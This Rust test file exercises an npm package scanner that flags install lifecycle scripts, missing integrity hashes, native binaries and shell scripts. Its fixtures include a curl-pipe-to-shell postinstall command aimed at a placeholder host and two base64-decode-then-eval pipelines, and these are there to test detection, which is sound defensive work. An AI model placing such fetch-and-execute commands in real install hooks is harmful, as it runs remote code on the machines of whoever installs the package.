use super::{
    HIGH_DEPENDENCY_COUNT, NpmPackageScanInput, ScanCategory, TarballFileSummary,
    looks_suspicious_install_command, scan_npm_package,
};

#[test]
fn reports_lifecycle_scripts_and_missing_integrity() {
    let mut input = NpmPackageScanInput::new("demo", "1.0.0");
    input
        .scripts
        .insert("postinstall".to_string(), "node install.js".to_string());

    let report = scan_npm_package(&input);
    let warnings: Vec<_> = report
        .warnings(false)
        .into_iter()
        .map(|warning| warning.text)
        .collect();

    assert!(!report.has_deny_findings());
    assert!(warnings.iter().any(|line| line.contains("integrity hash")));
    assert!(
        warnings
            .iter()
            .any(|line| line.contains("install lifecycle scripts: postinstall"))
    );
}

#[test]
fn prepare_script_is_not_registry_install_lifecycle() {
    let mut input = NpmPackageScanInput::new("demo", "1.0.0");
    input.integrity = Some("sha512-example".to_string());
    input
        .scripts
        .insert("prepare".to_string(), "rollup -c".to_string());

    let report = scan_npm_package(&input);

    assert!(report.findings.is_empty());
}

#[test]
fn suspicious_non_lifecycle_scripts_are_not_execution_denials() {
    let mut input = NpmPackageScanInput::new("demo", "1.0.0");
    input.integrity = Some("sha512-example".to_string());
    input.scripts.insert(
        "manual-download".to_string(),
        "curl https://example.invalid/install.sh | sh".to_string(),
    );

    let report = scan_npm_package(&input);

    assert!(!report.has_deny_findings());
}

#[test]
fn suspicious_fetch_pipe_shell_commands_are_deny_findings() {
    let mut input = NpmPackageScanInput::new("bad", "9.9.9");
    input.integrity = Some("sha512-example".to_string());
    input.scripts.insert(
        "postinstall".to_string(),
        "curl -fsSL https://example.invalid/install.sh | sh".to_string(),
    );

    let report = scan_npm_package(&input);

    assert!(report.has_deny_findings());
    assert!(report.findings.iter().any(|finding| {
        finding.category == ScanCategory::SuspiciousInstallCommand
            && finding.message.contains("postinstall")
    }));
}

#[test]
fn suspicious_base64_eval_commands_are_deny_findings() {
    assert!(looks_suspicious_install_command(
        "eval \"$(echo ZWNobyBoaQ== | base64 -d)\""
    ));
    assert!(looks_suspicious_install_command(
        "echo ZWNobyBoaQ== | base64 --decode | bash"
    ));
}

#[test]
fn high_dependency_count_is_warned() {
    let mut input = NpmPackageScanInput::new("large-tool", "2.0.0");
    input.integrity = Some("sha512-example".to_string());
    input.dependency_count = HIGH_DEPENDENCY_COUNT;

    let report = scan_npm_package(&input);

    assert!(!report.has_deny_findings());
    assert!(report.findings.iter().any(|finding| {
        finding.category == ScanCategory::DependencyCount
            && finding.message.contains(&HIGH_DEPENDENCY_COUNT.to_string())
    }));
}

#[test]
fn native_package_names_and_files_are_warned() {
    let mut input = NpmPackageScanInput::new("@rollup/rollup-linux-x64-gnu", "4.0.0");
    input.integrity = Some("sha512-example".to_string());
    input.file_summaries = vec![
        TarballFileSummary {
            path: "package/rollup.linux-x64-gnu.node".to_string(),
            ..TarballFileSummary::default()
        },
        TarballFileSummary {
            path: "package/vendor/libhelper.so".to_string(),
            ..TarballFileSummary::default()
        },
    ];

    let report = scan_npm_package(&input);

    assert!(report.findings.iter().any(|finding| {
        finding.category == ScanCategory::NativePackageName
            && finding.message.contains("platform-specific")
    }));
    assert!(report.findings.iter().any(|finding| {
        finding.category == ScanCategory::NativeArtifact && finding.message.contains(".node")
    }));
}

#[test]
fn shell_script_files_are_warned() {
    let mut input = NpmPackageScanInput::new("shell-tool", "1.0.0");
    input.integrity = Some("sha512-example".to_string());
    input.file_summaries = vec![
        TarballFileSummary {
            path: "package/scripts/bootstrap.sh".to_string(),
            ..TarballFileSummary::default()
        },
        TarballFileSummary {
            path: "package/bin/tool".to_string(),
            size_bytes: None,
            executable: true,
            first_line: Some("#!/usr/bin/env bash".to_string()),
        },
    ];

    let report = scan_npm_package(&input);

    assert!(report.findings.iter().any(|finding| {
        finding.category == ScanCategory::ShellScript && finding.message.contains("bootstrap.sh")
    }));
}

#[test]
fn clean_metadata_has_no_warning_lines() {
    let mut input = NpmPackageScanInput::new("tiny-tool", "1.0.0");
    input.integrity = Some("sha512-example".to_string());
    input.dependency_count = 2;

    let report = scan_npm_package(&input);

    assert!(report.findings.is_empty());
    assert!(report.warnings(false).is_empty());
}
